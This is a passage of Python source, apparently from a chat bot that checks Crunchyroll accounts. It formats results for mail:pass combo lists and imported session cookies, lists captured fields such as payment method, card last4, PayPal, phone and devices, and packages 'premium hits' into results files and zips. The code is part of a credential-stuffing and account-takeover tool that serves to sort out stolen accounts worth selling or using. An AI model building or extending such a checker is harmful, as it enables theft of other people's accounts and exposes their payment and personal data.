        return "%s •••• %s" % (_fmt(pay.get("type"), "Card"),
                               pay["last4"])
    source = account.get("payment_source")
    if source:
        return "billed via %s" % source
    return "—"

def format_crunchy_failure(verdict, tried, total, detail):
    """Failure reply: what went wrong and what to do next (HTML)."""
    if verdict == "invalid_code":
        return (
            "<b>%s Crunchyroll TV login failed — code invalid or "
            "expired.</b>\n\n"
            "Crunchyroll rejected the code on all %d account(s) tried.\n"
            "The code changes every minute or so — get a fresh code\n"
            "from the TV and send it here right away."
            % (uiformat.pe("error", "❌"), tried))
    if verdict == "bad_cookie":
        return (
            "<b>%s Crunchyroll TV login failed — session expired.</b>\n\n"
            "%s\n"
            "Re-export a FRESH Crunchyroll session from your browser\n"
            "and send the file again."
            % (uiformat.pe("error", "❌"),
               detail or "etp_rt invalid"))
    if verdict == "no_accounts":
        return (
            "<b>%s No valid Crunchyroll accounts loaded.</b>\n\n"
            "Send a Crunchyroll cookie file first (/crunchytv) so I\n"
            "have a live account to try, then send the 6-character\n"
            "code from the TV."
            % uiformat.pe("error", "❌"))
    return (
        "<b>%s Crunchyroll TV login failed.</b>\n\n"
        "Tried %d/%d account(s): %s\n\n"
        "Try again with a fresh code from the TV."
        % (uiformat.pe("error", "❌"), tried, total,
           detail or "no success signal"))


# ------------------------------------------------- mail:pass rendering
CAPTURE_ROWS = [
    ("👑 Premium", "is_premium"),
    ("🔥 Plan", "plan"),
    ("🧾 Plan SKU", "plan_sku"),
    ("📋 Plan Detail", "plan_detail"),
    ("📺 Streams", "streams"),
    ("🔁 Subscription", "subscription"),
    ("✅ Subscribable", "subscribable"),
    ("📅 Since / Effective", "since"),
    ("⏳ Expiry", "expiry"),
    ("🧾 Next Billing", "next_billing"),
    ("📆 Days Left", "days_left"),
    ("♻️ Auto-Renew", "auto_renew"),
    ("🆓 Free Trial", "active_free_trial"),
    ("🎁 Trial Duration", "free_trial_duration"),
    ("📌 Sub Status", "subscription_status"),
    ("⏸️ On Hold", "on_hold"),
    ("🕊️ In Grace", "in_grace"),
    ("💲 Price", "price"),
    ("💱 Currency", "currency"),
    ("🏷️ Discount", "discount"),
    ("📉 Monthly Eq", "monthly_eq"),
    ("🔄 Cycle", "cycle"),
    ("💳 Payment Method", "payment_method"),
    ("🧾 Payment Name", "payment_name"),
    ("🏦 Payment Source", "payment_source"),
    ("💳 Card Brand", "card_brand"),
    ("🔢 Card Last4", "card_last4"),
    ("🅿️ PayPal", "paypal"),
    ("⚡ Pix", "pix"),
    ("📲 UPI", "upi"),
    ("✔️ Payment Status", "payment_status"),
    ("📅 Payment Expires", "payment_expires"),
    ("🌐 Payment Country", "payment_country"),
    ("🧾 Invoice Status", "invoice_status"),
    ("💵 Invoice Amount", "invoice_amount"),
    ("🗓️ Invoice Date", "invoice_date"),
    ("👤 Profile", "profile_name"),
    ("🎭 Profile Type", "profile_type"),
    ("👥 Profiles", "profiles_count"),
    ("👥 Profiles List", "profiles_list"),
    ("📱 Devices", "devices_count"),
    ("🖥️ Device List", "devices_list"),
    ("✨ Benefits", "benefits_list"),
    ("📧 Email", "email_masked"),
    ("✅ Email Verified", "email_verified"),
    ("📞 Phone", "phone"),
    ("🌍 Country", "country"),
    ("🗓️ Member Since", "member_since"),
    ("🆔 Account ID", "account_id"),
    ("🔢 External ID", "external_id"),
    ("🔑 Has Password", "has_password"),
    ("🔞 Maturity Rating", "maturity_rating"),
    ("🚪 Login Method", "login_method"),
    ("🕐 Checked At", "checked_at"),
]
CAPTURE_GROUPS = [
    ("Subscription", "crunchy", "🔥",
     ["is_premium", "plan", "plan_sku", "plan_detail", "streams",
      "subscription", "subscribable", "since", "expiry",
      "next_billing", "days_left", "auto_renew",
      "active_free_trial", "free_trial_duration",
      "subscription_status", "on_hold", "in_grace"]),
    ("Payment", "money", "💳",
     ["price", "currency", "discount", "monthly_eq", "cycle",
      "payment_method", "payment_name", "payment_source",
      "card_brand",
      "card_last4", "paypal", "pix", "upi", "payment_status",
      "payment_expires", "payment_country", "invoice_status",
      "invoice_amount", "invoice_date"]),
    ("Account", "user", "👤",
     ["profile_name", "profile_type", "profiles_count",
      "profiles_list", "devices_count", "devices_list",
      "benefits_list", "email_masked", "email_verified", "phone",
      "country", "member_since", "account_id", "external_id",
      "has_password", "maturity_rating", "login_method",
      "checked_at"]),
]
# last4/PayPal/Pix/UPI come from subs-v4 currentPaymentMethod.name
# (live shape 2026-12-14). Store-billed (Google/Apple/Amazon)
# subs have no card on file with Crunchyroll — payment source
# says who bills it; last4 stays — honestly.

def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, mailpass=mailpass)


def format_crunchy_card(cap, footer=None):
    cap = dict(cap or {})
    if not cap.get("email_masked") and cap.get("email"):
        cap["email_masked"] = sc.mask_email(cap["email"])
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          CAPTURE_GROUPS, footer=footer)


def format_crunchy_check_failure(verdict, detail):
    if verdict == "password_reset_required":
        detail = ("Crunchyroll demands a password reset for this "
                  "account — reset it on crunchyroll.com, then "
                  "check again. " + (detail or ""))
        verdict = "login_rejected"
    return sc.format_failure(SERVICE, EMOJI, verdict, detail,
                             "crunchy")


def format_crunchy_check_progress(done, total, hits=0, premium=0,
                                  free=0, failed=0,
                                  stage="checking", skipped=0, elapsed_s=None, last_hits=None, bad=None, errors=None,
                                  on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total,
                              hits=premium, premium=premium,
                              free=free, failed=failed,
                              stage=stage, skipped=skipped,
                              elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)


def format_crunchy_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, "crunchytv", results,
                             total, meta=meta, stopped=stopped)


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    """Premium-only results: free/failed counted in the header,
    excluded below; mail:pass on premium hits only."""
    return sc.render_results(SERVICE, CAPTURE_ROWS, (), results,
                             source_name, meta=meta,
                             stopped=stopped, total=total)


def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, (), results,
                        source_name)


def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS, (), results,
                                source_name)
